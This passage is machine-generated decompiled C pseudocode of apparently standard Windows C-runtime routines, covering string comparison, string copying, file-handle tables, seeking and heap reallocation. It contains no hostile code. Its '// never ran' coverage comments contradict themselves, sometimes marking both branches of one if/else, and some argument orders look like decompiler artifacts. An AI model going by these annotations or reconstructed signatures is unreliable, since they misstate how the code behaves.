    *(int *)v21 &= 0xfffffffdU;
    return v20;
  }
  if (frame.f_c != 0) {
    // never ran
    v22 = frame.f_8 + 112;
    *(int *)v22 &= 0xfffffffdU;
  }
  return 0;
}


int __cdecl sub_40a8d1(int a1, int a2, int a3)
{

  return sub_40a6cd(a1, a2, a3, 0);
}


int __cdecl sub_40a8eb(int a1, int a2, int a3, int a4)
{
  typedef struct {
    unsigned __int8 unknown_0[4];
    int f_4;
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  unsigned __int8 v2;
  int v3;
  int v4;
  unsigned __int16 v5;
  unsigned __int8 v6;
  unsigned __int16 v7;
  unsigned __int8 v8;
  unsigned __int8 v9;
  int v10;
  unsigned __int8 v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  int v18;
  int v19;
  int v20;
  LocalFrame frame;

  if (a3 == 0) {
    // never ran
    return 0;
  }
  sub_403bbb(&frame, 0, a4);
  v1 = frame.f_4;
  if (*(int *)(v1 + 8) != 0) {
    // never ran
    if (a1 != 0) {
      if (a2 != 0) {
        while (a3 != 0) {
          v2 = *(_BYTE *)a1;
          v3 = a3 - 1;
          v4 = a1 + 1;
          if ((unsigned __int8)(*(_BYTE *)((unsigned int)v2 + v1 + 29) & 4) == 0) {
            v5 = v2;
          }
          else {
            if (v3 == 0) {
              v6 = *(_BYTE *)a2;
              if ((unsigned __int8)(*(_BYTE *)((unsigned int)v6 + v1 + 29) & 4) != 0) {
                goto LABEL_40a9b3;
              }
              a3 = v3;
              a1 = v4;
              v7 = v6;
              v5 = 0;
              goto LABEL_40aa0c;
            }
            v8 = *(_BYTE *)v4;
            if (v8 != 0) {
              v4 = a1 + 2;
              v5 = (unsigned __int16)((unsigned __int16)v2 << 8 | (unsigned __int16)v8);
            }
            else {
              v5 = 0;
            }
          }
          v9 = *(_BYTE *)a2;
          v10 = a2 + 1;
          if ((unsigned __int8)(*(_BYTE *)((unsigned int)v9 + v1 + 29) & 4) == 0) {
            a3 = v3;
            a1 = v4;
            a2 = v10;
            v7 = v9;
          }
          else {
            if (v3 != 0) {
              v11 = *(_BYTE *)v10;
              v3 = a3 - 2;
              if (v11 != 0) {
                a3 = v3;
                a1 = v4;
                a2 += 2;
                v7 = (unsigned __int16)((unsigned __int16)v9 << 8 | (unsigned __int16)v11);
                goto LABEL_40aa0c;
              }
            }
            a3 = v3;
            a1 = v4;
            a2 = v10;
            v7 = 0;
          }
LABEL_40aa0c:
          if (v7 != v5) {
            v12 = ((v7 < v5) << 1) - 1;
            if (frame.f_c == 0) {
              return v12;
            }
            v13 = frame.f_8 + 112;
            *(int *)v13 &= 0xfffffffdU;
            return v12;
          }
          if (v5 == 0) {
            goto LABEL_40a9b3;
          }
        }
LABEL_40a9b3:
        if (frame.f_c != 0) {
          v14 = frame.f_8 + 112;
          *(int *)v14 &= 0xfffffffdU;
        }
        v12 = 0;
      }
      else {
        v15 = sub_402f63();
        *(int *)v15 = 22;
        sub_403248();
        if (frame.f_c != 0) {
          v16 = frame.f_8 + 112;
          *(int *)v16 &= 0xfffffffdU;
        }
        v12 = 0x7fffffff;
      }
    }
    else {
      v17 = sub_402f63();
      *(int *)v17 = 22;
      sub_403248();
      if (frame.f_c != 0) {
        v18 = frame.f_8 + 112;
        *(int *)v18 &= 0xfffffffdU;
      }
      v12 = 0x7fffffff;
    }
    return v12;
  }
  v19 = sub_40d764(a1, a2, a3);
  if (frame.f_c == 0) {
    // never ran
    return v19;
  }
  v20 = frame.f_8 + 112;
  *(int *)v20 &= 0xfffffffdU;
  return v19;
}


int __cdecl sub_40aa37(int a1, int a2, int a3)
{

  return sub_40a8eb(a1, a2, a3, 0);
}


__int64 __cdecl sub_40ab94(int a1)
{

  return (*(code *)a1)();
}


__int64 __cdecl sub_40ab97(int a1, int a2, int a3, int a4)
{
  int v1;
  int file_position;
  int error_code;
  int v4;
  int v5;
  int var_8;

  var_8 = a3;
  v1 = sub_40b002(a1);
  if (v1 != -1) {
    // never ran
    file_position = SetFilePointer(v1, a2,&var_8, a4);
    if (file_position == -1) {
      error_code = GetLastError();
      if (error_code != 0) {
        sub_402f89(error_code);
        return -1;
      }
    }
    v4 = *(int *)((a1 >> 5) * 4 + (int)&dword_51a200) + ((a1 & 0x1f) << 6) + 4;
    *(_BYTE *)v4 &= 253;
    return CONCAT44((unsigned int)var_8,(unsigned int)file_position);
  }
  v5 = sub_402f63();
  *(int *)v5 = 9;
  return -1;
}


int __cdecl sub_40acfc(int a1)
{

  return sub_40b10a(*(int *)(a1 + 8));
}


int __cdecl sub_40ad06(int a1)
{
  int v1;
  unsigned int v2;

  dword_519e10++;
  v1 = sub_408789(4096);
  *(int *)(a1 + 8) = v1;
  if (v1 == 0) {
    // never ran
    *(int *)(a1 + 12) |= 4;
    *(int *)(a1 + 8) = a1 + 20;
    *(int *)(a1 + 24) = 2;
  }
  else {
    // never ran
    *(int *)(a1 + 12) |= 8;
    *(int *)(a1 + 24) = 4096;
  }
  v2 = *(_DWORD *)(a1 + 8);
  *(__int64 *)a1 = v2;
  return v2;
}


int __cdecl sub_40ad4f(int a1)
{
  int v1;
  int v2;
  _BYTE var_8_1 [4];
  _BYTE auStack_res4 [4];

  *(int *)auStack_res4 = a1;
  if (dword_413038 == -2) {
    // never ran
    sub_40d824();
  }
  v1 = dword_413038;
  if (v1 == -1) {
    // never ran
    return 0xffff;
  }
  v2 = WriteConsoleW(v1, auStack_res4, 1, var_8_1, 0);
  if (v2 == 0) {
    // never ran
    return 0xffff;
  }
  return (unsigned int)v2 & 0xffff0000U | (unsigned int)*(_WORD *)auStack_res4;
}


int __cdecl sub_40ad91(int a1, int a2, int a3, int a4)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[3];
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int length;
  int v5;
  int v6;
  int length2;
  int v8;
  int v9;
  int v10;
  LocalFrame frame;

  if (a2 != 0 && a3 != 0) {
    // never ran
    if (*(_BYTE *)a2 != 0) {
      sub_403bbb(&frame, 0, a4);
      if (*(int *)(frame.f_0 + 20) != 0) {
        v1 = sub_409dd0(*(_BYTE *)a2,&frame);
        if (v1 != 0) {
          v2 = frame.f_0;
          v3 = *(int *)(v2 + 172);
          if (v3 >= 2 && a3 >= v3) {
            length = MultiByteToWideChar(*(int *)(v2 + 4), 9, a2, v3, a1,(unsigned int)(a1 != 0));
            v2 = frame.f_0;
            if (length != 0) {
              goto LABEL_40ae46;
            }
          }
          if ((unsigned int)a3 < *(_DWORD *)(v2 + 172) || *(_BYTE *)(a2 + 1) == 0) {
            goto LABEL_40ae61;
          }
LABEL_40ae46:
          v5 = *(int *)(v2 + 172);
          if (frame.f_c == 0) {
            return v5;
          }
          v6 = frame.f_8 + 112;
          *(int *)v6 &= 0xfffffffdU;
          return v5;
        }
        length2 = MultiByteToWideChar(*(int *)(frame.f_0 + 4), 9, a2, 1, a1,(unsigned int)(a1 != 0));
        if (length2 != 0) {
          goto LABEL_40addf;
        }
LABEL_40ae61:
        v8 = sub_402f63();
        *(int *)v8 = 42;
        if (frame.f_c != 0) {
          v9 = frame.f_8 + 112;
          *(int *)v9 &= 0xfffffffdU;
        }
        return -1;
      }
      if (a1 != 0) {
        *(_WORD *)a1 = *(_BYTE *)a2;
      }
LABEL_40addf:
      if (frame.f_c != 0) {
        v10 = frame.f_8 + 112;
        *(int *)v10 &= 0xfffffffdU;
      }
      return 1;
    }
    if (a1 != 0) {
      *(_WORD *)a1 = 0;
    }
  }
  return 0;
}


int __cdecl sub_40aea7(int a1, int a2, int a3)
{

  return sub_40ad91(a1, a2, a3, 0);
}


int __cdecl sub_40aefb(int a1, int a2)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;

  if (a1 >= 0 && (*(_DWORD *)&dword_51a1f4) > (unsigned int)a1) {
    // never ran
    v1 = (a1 >> 5) * 4 + (int)&dword_51a200;
    v2 = (a1 & 0x1f) << 6;
    if (*(int *)(v2 + *(int *)v1) == -1) {
      if (dword_412038 == 1) {
        if (a1 == 0) {
          v3 = -10;
        }
        else if (a1 == 1) {
          v3 = -11;
        }
        else {
          if (a1 != 2) {
            *(int *)(v2 + *(int *)v1) = a2;
            return 0;
          }
          v3 = -12;
        }
        SetStdHandle(v3, a2);
      }
      *(int *)(v2 + *(int *)v1) = a2;
      return 0;
    }
  }
  v4 = sub_402f63();
  *(int *)v4 = 9;
  v5 = sub_402f76();
  *(int *)v5 = 0;
  return -1;
}


int __cdecl sub_40af7c(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;

  if (a1 >= 0 && (*(_DWORD *)&dword_51a1f4) > (unsigned int)a1) {
    // never ran
    v1 = (a1 >> 5) * 4 + (int)&dword_51a200;
    v2 = *(int *)v1;
    v3 = (a1 & 0x1f) << 6;
    if ((unsigned __int8)(*(_BYTE *)(v2 + v3 + 4) & 1) != 0 && *(int *)(v2 + v3) != -1) {
      if (dword_412038 == 1) {
        if (a1 == 0) {
          v4 = -10;
        }
        else if (a1 == 1) {
          v4 = -11;
        }
        else {
          if (a1 != 2) {
            *(int *)(v3 + *(int *)v1) = -1;
            return 0;
          }
          v4 = -12;
        }
        SetStdHandle(v4, 0);
      }
      *(int *)(v3 + *(int *)v1) = -1;
      return 0;
    }
  }
  v5 = sub_402f63();
  *(int *)v5 = 9;
  v6 = sub_402f76();
  *(int *)v6 = 0;
  return -1;
}


int __cdecl sub_40b002(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;

  if (a1 != -2) {
    // never ran
    if (a1 >= 0 && (*(_DWORD *)&dword_51a1f4) > (unsigned int)a1) {
      v1 = *(int *)((a1 >> 5) * 4 + (int)&dword_51a200);
      v2 = (a1 & 0x1f) << 6;
      if ((unsigned __int8)(*(_BYTE *)(v2 + v1 + 4) & 1) != 0) {
        return *(int *)(v2 + v1);
      }
    }
    v3 = sub_402f76();
    *(int *)v3 = 0;
    v4 = sub_402f63();
    *(int *)v4 = 9;
    sub_403248();
    return -1;
  }
  v5 = sub_402f76();
  *(int *)v5 = 0;
  v6 = sub_402f63();
  *(int *)v6 = 9;
  return -1;
}


int __cdecl sub_40b06b(int a1)
{
  int v1;
  unsigned __int8 v2;
  int v3;
  int v4;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = ((a1 & 0x1f) << 6) + *(int *)((a1 >> 5) * 4 + (int)&dword_51a200);
  if (*(int *)(v1 + 8) != 0) {
    // never ran
    v2 = 1;
  }
  else {
    // never ran
    sub_407db7(10);
    if (*(int *)(v1 + 8) != 0) {
      v2 = 1;
    }
    else {
      v3 = InitializeCriticalSectionAndSpinCount(v1 + 12, 4000);
      v4 = v1 + 8;
      (*(int *)v4)++;
      v2 = v3 != 0;
    }
    sub_40b101();
  }
  if (v2 == 0) {
    // never ran
    return v2;
  }
  EnterCriticalSection(*(int *)((a1 >> 5) * 4 + (int)&dword_51a200) + ((a1 & 0x1f) << 6) + 12);
  return v2;
}


int __cdecl sub_40b101(void)
{

  return sub_407cde(10);
}


int __cdecl sub_40b10a(int a1)
{

  return LeaveCriticalSection(*(int *)((a1 >> 5) * 4 + (int)&dword_51a200) + ((a1 & 0x1f) << 6) + 12);
}


int __cdecl sub_40b131(void)
{
  int v1;
  int v2;
  unsigned __int8 v3;
  int v4;
  int v5;
  unsigned int v6;
  int v7;
  int v8;
  int v9;
  int v10;

  // right only while nothing it calls raises an exception: what it does then is not written
  v1 = sub_407cf5(11);
  if (v1 == 0) {
    // never ran
    return -1;
  }
  sub_407db7(11);
  v2 = -1;
  v3 = 0;
  for (v4 = 0; v4 <= 63; v4++) {
    // never ran
    v5 = *(int *)(v4 * 4 + (int)&dword_51a200);
    if (v5 == 0) {
      v6 = sub_4087ce(32, 64);
      if (v6 == 0) {
        sub_40b2c1();
        return v2;
      }
      v7 = v4 * 4 + (int)&dword_51a200;
      *(_DWORD *)v7 = v6;
      dword_51a1f4 += 32;
      while (*(_DWORD *)v7 + 2048 > v6) {
        *(_BYTE *)(v6 + 4) = 0;
        *(int *)v6 = -1;
        *(_BYTE *)(v6 + 5) = 10;
        *(int *)(v6 + 8) = 0;
        v6 += 64;
      }
      v2 = v4 << 5;
      *(_BYTE *)(*(int *)((v2 >> 5) * 4 + (int)&dword_51a200) + 4) = 1;
      v8 = sub_40b06b(v2);
      if (v8 != 0) {
        sub_40b2c1();
        return v2;
      }
      v2 = -1;
      sub_40b2c1();
      return v2;
    }
    while (*(_DWORD *)(v4 * 4 + (int)&dword_51a200) + 2048 > (unsigned int)v5) {
      if ((unsigned __int8)(*(_BYTE *)(v5 + 4) & 1) == 0) {
        if (*(int *)(v5 + 8) == 0) {
          sub_407db7(10);
          if (*(int *)(v5 + 8) == 0) {
            v9 = InitializeCriticalSectionAndSpinCount(v5 + 12, 4000);
            if (v9 != 0) {
              (*(int *)(v5 + 8))++;
            }
            else {
              v3 = 1;
            }
          }
          sub_40b203();
        }
        if (v3 == 0) {
          v10 = v5 + 12;
          EnterCriticalSection(v10);
          if ((unsigned __int8)(*(_BYTE *)(v5 + 4) & 1) == 0) {
            *(_BYTE *)(v5 + 4) = 1;
            *(int *)v5 = -1;
            v2 = (v5 - *(int *)(v4 * 4 + (int)&dword_51a200) >> 6) + (v4 << 5);
            goto LABEL_40b22d;
          }
          LeaveCriticalSection(v10);
        }
      }
      v5 += 64;
    }
LABEL_40b22d:
    if (v2 != -1) {
      sub_40b2c1();
      return v2;
    }
  }
  sub_40b2c1();
  return v2;
}


int __cdecl sub_40b203(void)
{

  return sub_407cde(10);
}


int __cdecl sub_40b2c1(void)
{

  return sub_407cde(11);
}


int __cdecl sub_40b4b6(int a1)
{

  return sub_40cd3a(a1, 0, 10);
}


int __cdecl sub_40b4cc(int a1, int a2, int a3, int a4)
{
  int v1;
  int v2;
  int v3;
  unsigned __int8 v4;
  int v5;
  unsigned __int8 v6;
  int v7;
  unsigned __int8 v8;
  int v9;

  if (a4 != 0) {
    // never ran
    if (a1 == 0) {
      goto LABEL_40b4f9;
    }
  }
  else {
    // never ran
    if (a1 == 0) {
      if (a2 != 0) {
        goto LABEL_40b4f9;
      }
      return 0;
    }
  }
  if (a2 != 0) {
    // never ran
    if (a4 == 0) {
      *(_BYTE *)a1 = 0;
      return 0;
    }
    if (a3 != 0) {
      if (a4 != -1) {
        v1 = a3 - a1;
        v2 = a1;
        v3 = a2;
        while (true) {
          v4 = *(_BYTE *)(v1 + v2);
          *(_BYTE *)v2 = v4;
          v2++;
          if (v4 == 0) {
            break;
          }
          v3--;
          if (v3 == 0) {
            goto LABEL_40b551;
          }
          a4--;
          if (a4 == 0) {
            goto LABEL_40b551;
          }
        }
LABEL_40b551:
        if (a4 == 0) {
          *(_BYTE *)v2 = 0;
        }
      }
      else {
        v5 = a1 - a3;
        for (v3 = a2; v3 != 0; v3--) {
          v6 = *(_BYTE *)a3;
          *(_BYTE *)(v5 + a3) = v6;
          if (v6 == 0) {
            break;
          }
          a3++;
        }
      }
      if (v3 != 0) {
        return 0;
      }
      if (a4 != -1) {
        *(_BYTE *)a1 = 0;
        v7 = sub_402f63();
        *(int *)v7 = 34;
        v8 = 34;
        sub_403248();
        return v8;
      }
      *(_BYTE *)(a1 + a2 - 1) = 0;
      return 80;
    }
    *(_BYTE *)a1 = 0;
  }
LABEL_40b4f9:
  v9 = sub_402f63();
  *(int *)v9 = 22;
  v8 = 22;
  sub_403248();
  return v8;
}


int __cdecl sub_40b590(unsigned int a1, int a2)
{
  unsigned __int8 v1;
  unsigned __int8 v2;
  unsigned __int8 v3;
  unsigned __int16 v4;
  unsigned __int8 v5;
  unsigned __int8 v6;
  int v7;
  unsigned __int8 v8;
  unsigned __int8 v9;
  unsigned __int8 v10;
  unsigned __int8 v11;

  if ((a1 & 3) != 0) {
    // never ran
    if ((a1 & 1) != 0) {
      v1 = *(_BYTE *)a1;
      a1++;
      v2 = *(_BYTE *)a2;
      if (v1 != v2) {
        v3 = v1 < v2;
        return (unsigned int)v3 * -2 + 1;
      }
      a2++;
      if (v1 == 0) {
        return 0;
      }
      if ((a1 & 2) == 0) {
        goto LABEL_40b5a0;
      }
    }
    v4 = *(_WORD *)a1;
    v5 = *(_BYTE *)a2;
    if ((unsigned __int8)v4 != v5) {
      v3 = (unsigned __int8)v4 < v5;
      return (unsigned int)v3 * -2 + 1;
    }
    if ((unsigned __int8)v4 == 0) {
      return 0;
    }
    v6 = *(_BYTE *)(a2 + 1);
    if ((unsigned __int8)(v4 >> 8) != v6) {
      v3 = (unsigned __int8)(v4 >> 8) < v6;
      return (unsigned int)v3 * -2 + 1;
    }
    if ((unsigned __int8)(v4 >> 8) == 0) {
      return 0;
    }
    a1 += 2;
    a2 += 2;
  }
LABEL_40b5a0:
  while (true) {
    // never ran
    v7 = *(int *)a1;
    v8 = *(_BYTE *)a2;
    if ((unsigned __int8)v7 != v8) {
      v3 = (unsigned __int8)v7 < v8;
      break;
    }
    if ((unsigned __int8)v7 == 0) {
      return 0;
    }
    v9 = *(_BYTE *)(a2 + 1);
    if ((unsigned __int8)((unsigned int)v7 >> 8) != v9) {
      v3 = (unsigned __int8)((unsigned int)v7 >> 8) < v9;
      break;
    }
    if ((unsigned __int8)((unsigned int)v7 >> 8) == 0) {
      return 0;
    }
    v10 = *(_BYTE *)(a2 + 2);
    if ((unsigned __int8)((unsigned int)v7 >> 16) != v10) {
      v3 = (unsigned __int8)((unsigned int)v7 >> 16) < v10;
      break;
    }
    if ((unsigned __int8)((unsigned int)v7 >> 16) == 0) {
      return 0;
    }
    v11 = *(_BYTE *)(a2 + 3);
    if ((unsigned __int8)((unsigned int)v7 >> 24) != v11) {
      v3 = (unsigned __int8)((unsigned int)v7 >> 24) < v11;
      break;
    }
    a1 += 4;
    a2 += 4;
    if ((unsigned __int8)((unsigned int)v7 >> 24) == 0) {
      return 0;
    }
  }
  return (unsigned int)v3 * -2 + 1;
}


int __cdecl sub_40b94f(int a1, unsigned int a2)
{
  int v1;
  int v2;
  int v3;
  int error_code;
  int v5;
  int v6;
  int error_code2;
  int v8;
  int v9;

  if (a1 == 0) {
    // never ran
    return sub_401c2b(a2);
  }
  if (a2 != 0) {
    // never ran
    while (a2 < 0xffffffe1U) {
      if (a2 == 0) {
        a2 = 1;
      }
      v1 = HeapReAlloc(dword_519e00, 0, a1, a2);
      if (v1 == 0) {
        if (dword_519e08 != 0) {
          v2 = sub_402fbb(a2);
          if (v2 != 0) {
            continue;
          }
          v3 = sub_402f63();
          error_code = GetLastError();
          v5 = sub_402f21(error_code);
          *(int *)v3 = v5;
          v1 = 0;
          return v1;
        }
        v6 = sub_402f63();
        error_code2 = GetLastError();
        v8 = sub_402f21(error_code2);
        *(int *)v6 = v8;
      }
      return v1;
    }
    sub_402fbb(a2);
    v9 = sub_402f63();
    *(int *)v9 = 12;
    v1 = 0;
    return v1;
  }
  sub_403258(a1);
  return 0;
}


int __cdecl sub_40b9fc(int a1, unsigned int a2, unsigned int a3)
{
  unsigned int v1;
  unsigned int v2;
  int v3;
  int v4;

  if (a2 == 0 || a3 <= 0xffffffe0U / a2) {
    // never ran
    v1 = a2 * a3;
    if (a1 == 0) {
      v2 = 0;
    }
    else {
      v2 = sub_40b79e(a1);
    }
    v3 = sub_40b94f(a1, v1);
    if (v3 != 0 && v1 > v2) {
      sub_406850(v2 + v3, 0, v1 - v2);
    }
    return v3;
  }
  v4 = sub_402f63();
  *(int *)v4 = 12;
  return 0;
}


static int part1_FUN_40ba6a(int a1, int a2, unsigned __int16 *a3)
{
  unsigned __int16 v1;
  unsigned __int8 v2;
  int v3;
  int v4;
  unsigned __int8 v5;

  v1 = *a3;
  v2 = *(_BYTE *)a1;
  v3 = a1 + 1;
  if ((unsigned __int8)(*(_BYTE *)((unsigned int)v2 + a2 + 29) & 4) == 0) {
    v4 = v2 + a2;
    if ((unsigned __int8)(*(_BYTE *)(v4 + 29) & 0x10) != 0) {
      v2 = *(_BYTE *)(v4 + 285);
    }
  }
  else {
    v5 = *(_BYTE *)v3;
    if (v5 != 0) {
      v1 = (unsigned __int16)((unsigned __int16)v2 << 8 | (unsigned __int16)v5);
      a1 += 2;
      if (v1 < *(_WORD *)(a2 + 16) || *(_WORD *)(a2 + 18) < v1) {
        if (v1 < *(_WORD *)(a2 + 22) || *(_WORD *)(a2 + 24) < v1) {
          goto LABEL_40bb88;
        }
        v1 += *(_WORD *)(a2 + 26);
        goto LABEL_40bb88;
      }
      v1 += *(_WORD *)(a2 + 20);
      goto LABEL_40bb88;
    }
    v2 = 0;
  }
  a1 = v3;
  v1 = v2;
LABEL_40bb88:
  *a3 = v1;
  return a1;
}


int __cdecl sub_40ba6a(int a1, int a2, unsigned int a3, int a4)
{
  typedef struct {
    unsigned __int8 unknown_0[4];
    int f_4;
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  unsigned int index;
  unsigned __int16 v3;
  unsigned __int16 v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  LocalFrame frame;

  if (a3 == 0) {
    // never ran
    return 0;
  }
  sub_403bbb(&frame, 0, a4);
  v1 = frame.f_4;
  if (*(int *)(v1 + 8) != 0) {
    // never ran
    if (a1 != 0) {
      if (a2 != 0) {
        index = 0;
        while (index < a3) {
          a1 = part1_FUN_40ba6a(a1, v1,&v3);
          a2 = part1_FUN_40ba6a(a2, v1,&v4);
          if (v4 != v3) {
            v5 = ((v4 < v3) << 1) - 1;
            if (frame.f_c == 0) {
              return v5;
            }
            v6 = frame.f_8 + 112;
            *(int *)v6 &= 0xfffffffdU;
            return v5;
          }
          index++;
          if (v3 == 0) {
            break;
          }
        }
        if (frame.f_c != 0) {
          v7 = frame.f_8 + 112;
          *(int *)v7 &= 0xfffffffdU;
        }
        v5 = 0;
      }
      else {
        v8 = sub_402f63();
        *(int *)v8 = 22;
        sub_403248();
        if (frame.f_c != 0) {
          v9 = frame.f_8 + 112;
          *(int *)v9 &= 0xfffffffdU;
        }
        v5 = 0x7fffffff;
      }
    }
    else {
      v10 = sub_402f63();
      *(int *)v10 = 22;
      sub_403248();
      if (frame.f_c != 0) {
        v11 = frame.f_8 + 112;
        *(int *)v11 &= 0xfffffffdU;
      }
      v5 = 0x7fffffff;
    }
    return v5;
  }
  v12 = sub_40d711(a1, a2, a3);
  if (frame.f_c == 0) {
    // never ran
    return v12;
  }
  v13 = frame.f_8 + 112;
  *(int *)v13 &= 0xfffffffdU;
  return v12;
}


int __cdecl sub_40bc35(int a1, int a2, int a3)
{

  return sub_40ba6a(a1, a2, a3, 0);
}


int __cdecl sub_40bc4f(int a1, int a2, int a3, int a4, int a5, int a6, int a7, int a8)
{
  typedef struct {
    unsigned __int8 unknown_0[2078];
    int f_81e;
    int f_822;
    int f_826;
    int f_82a;
    int f_82e;
    int f_832;
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  unsigned __int8 v7;
  unsigned __int8 v8;
  int v9;
  unsigned __int8 v10;
  unsigned __int8 v11;
  int v12;
  unsigned int v13;
  int v14;
  unsigned int v15;
  int length;
  int v17;
  int v18;
  unsigned int v19;
  int v20;
  int length2;
  LocalFrame frame;
  int var_1C;
  _BYTE var_16 [14];

  if (a6 < 1) {
    // never ran
    if (a6 <= -2) {
      return 0;
    }
  }
  else {
    // never ran
    v1 = a6;
    v2 = a5;
    while (v1 != 0) {
      v1--;
      if (*(_BYTE *)v2 == 0) {
        goto LABEL_40bc86;
      }
      v2++;
    }
    v1 = -1;
LABEL_40bc86:
    a6 += -1 - v1;
  }
  if (a7 < 1) {
    // never ran
    if (a7 < -1) {
      return 0;
    }
  }
  else {
    // never ran
    v3 = a7;
    v4 = a2;
    while (v3 != 0) {
      v3--;
      if (*(_BYTE *)v4 == 0) {
        goto LABEL_40bca9;
      }
      v4++;
    }
    v3 = -1;
LABEL_40bca9:
    a7 += -1 - v3;
  }
  if (a8 == 0) {
    // never ran
    a8 = *(int *)(*(int *)a1 + 4);
  }
  if (a6 == 0 || a7 == 0) {
    // never ran
    if (a6 != a7) {
      if (a7 < 2) {
        if (a6 < 2) {
          frame.f_832 = (int)&var_1C;
          frame.f_82e = a8;
          v5 = GetCPInfo(a8,&var_1C);
          if (v5 == 0) {
            return 0;
          }
          if (a6 < 1) {
            if (a7 < 1) {
              goto LABEL_40bd80;
            }
            if ((unsigned int)var_1C < 2) {
              return 1;
            }
            for (v6 = (int)var_16; *(_BYTE *)v6 != 0; v6 += 2) {
              v7 = *(_BYTE *)(v6 + 1);
              if (v7 == 0) {
                return 1;
              }
              v8 = *(_BYTE *)a2;
              if (v8 >= *(_BYTE *)v6 && v7 >= v8) {
                frame.f_832 = 2;
                return frame.f_832;
              }
            }
            return 1;
          }
          if ((unsigned int)var_1C >= 2) {
            for (v9 = (int)var_16; *(_BYTE *)v9 != 0; v9 += 2) {
              v10 = *(_BYTE *)(v9 + 1);
              if (v10 == 0) {
                break;
              }
              v11 = *(_BYTE *)a5;
              if (v11 >= *(_BYTE *)v9 && v10 >= v11) {
                frame.f_832 = 2;
                return frame.f_832;
              }
            }
          }
        }
        frame.f_832 = 3;
        return frame.f_832;
      }
      return 1;
    }
    frame.f_832 = 2;
    return frame.f_832;
  }
LABEL_40bd80:
  frame.f_832 = 0;
  *(__int64 *)((int)&frame + 0x82a) = (unsigned int)a6;
  frame.f_826 = a5;
  frame.f_822 = 9;
  frame.f_81e = a8;
  v12 = MultiByteToWideChar(a8, 9, a5, frame.f_82a, frame.f_82e, 0);
  if (v12 != 0) {
    // never ran
    if (v12 >= 1) {
      frame.f_832 = -32;
      if (0xffffffe0U / (unsigned int)v12 >= 2) {
        v13 = (unsigned int)v12 * 2 + 8;
        if (v13 > 1024) {
          frame.f_832 = v13;
          v14 = sub_401c2b(v13);
          if (v14 == 0) {
            v15 = (int)&frame + 0x836;
            goto LABEL_40bde4;
          }
          *(int *)v14 = 56797;
          v15 = (int)&frame + 0x836;
        }
        else {
          v15 = (unsigned int)&frame + 0x836 - v13 & 0xfffffff0U;
          if (v15 == 0) {
            v14 = v15;
            goto LABEL_40bde4;
          }
          *(int *)v15 = 52428;
          v14 = v15;
        }
        v14 += 8;
LABEL_40bde4:
        goto LABEL_40bded;
      }
    }
    v15 = (int)&frame + 0x836;
    v14 = 0;
LABEL_40bded:
    if (v14 != 0) {
      *(int *)(v15 - 4) = v12;
      *(int *)(v15 - 8) = v14;
      *(int *)(v15 - 12) = a6;
      *(int *)(v15 - 16) = a5;
      *(int *)(v15 - 20) = 1;
      *(int *)(v15 - 24) = a8;
      length = MultiByteToWideChar(a8, 1, a5, a6, v14, v12);
      if (length == 0) {
        v17 = 0;
      }
      else {
        *(int *)(v15 - 4) = 0;
        *(__int64 *)(v15 - 12) = (unsigned int)a7;
        *(int *)(v15 - 16) = a2;
        *(int *)(v15 - 20) = 9;
        *(int *)(v15 - 24) = a8;
        v18 = MultiByteToWideChar(a8, 9, a2,*(int *)(v15 - 12),*(int *)(v15 - 8), 0);
        if (v18 == 0) {
          v17 = 0;
        }
        else {
          if (v18 >= 1) {
            *(int *)(v15 - 4) = -32;
            if (0xffffffe0U / (unsigned int)v18 >= 2) {
              v19 = (unsigned int)v18 * 2 + 8;
              if (v19 > 1024) {
                *(_DWORD *)(v15 - 4) = v19;
                v20 = sub_401c2b(v19);
                if (v20 == 0) {
                  goto LABEL_40be64;
                }
                *(int *)v20 = 56797;
              }
              else {
                v15 = v15 - v19 & 0xfffffff0U;
                if (v15 == 0) {
                  v20 = v15;
                  goto LABEL_40be64;
                }
                *(int *)v15 = 52428;
                v20 = v15;
              }
              v20 += 8;
LABEL_40be64:
              goto LABEL_40be6a;
            }
          }
          v20 = 0;
LABEL_40be6a:
          if (v20 == 0) {
            v17 = 0;
          }
          else {
            *(int *)(v15 - 4) = v18;
            *(int *)(v15 - 8) = v20;
            *(int *)(v15 - 12) = a7;
            *(int *)(v15 - 16) = a2;
            *(int *)(v15 - 20) = 1;
            *(int *)(v15 - 24) = a8;
            length2 = MultiByteToWideChar(a8, 1, a2, a7, v20, v18);
            if (length2 == 0) {
              v17 = 0;
            }
            else {
              *(int *)(v15 - 4) = v18;
              *(int *)(v15 - 8) = v20;
              *(int *)(v15 - 12) = v12;
              *(int *)(v15 - 16) = v14;
              *(int *)(v15 - 20) = a4;
              *(int *)(v15 - 24) = a3;
              v17 = CompareStringW(a3, a4, v14, v12, v20, v18);
            }
            *(int *)(v15 - 4) = v20;
            sub_40b86f(v20);
          }
        }
      }
      *(int *)(v15 - 4) = v14;
      sub_40b86f(v14);
      return v17;
    }
  }
  return 0;
}


int __cdecl sub_40bebd(int a1, int a2, int a3, int a4, int a5, int a6, int a7, int a8)
{
  typedef struct {
    unsigned __int8 unknown_0[8];
    int f_8;
    unsigned __int8 f_c;
  } LocalFrame;
  int v1;
  int v2;
  LocalFrame frame;

  sub_403bbb(&frame, 0, a1);
  v1 = sub_40bc4f(&frame, a6, a2, a3, a4, a5, a7, a8);
  if (frame.f_c == 0) {
    // never ran
    return v1;
  }
  v2 = frame.f_8 + 112;
  *(int *)v2 &= 0xfffffffdU;
  return v1;
}


int __cdecl sub_40bfe9(int a1, int a2)
{
  int v1;
  int v2;
  unsigned __int8 v3;

  for (v1 = dword_5197b4; *(int *)v1 != 0; v1 += 4) {
    // never ran
    v2 = sub_40905e(a2,*(int *)v1, a1);
    if (v2 == 0) {
      v3 = *(_BYTE *)(a1 + *(int *)v1);
      if (v3 == '=' || v3 == 0) {
        return v1 - dword_5197b4 >> 2;
      }
    }
  }
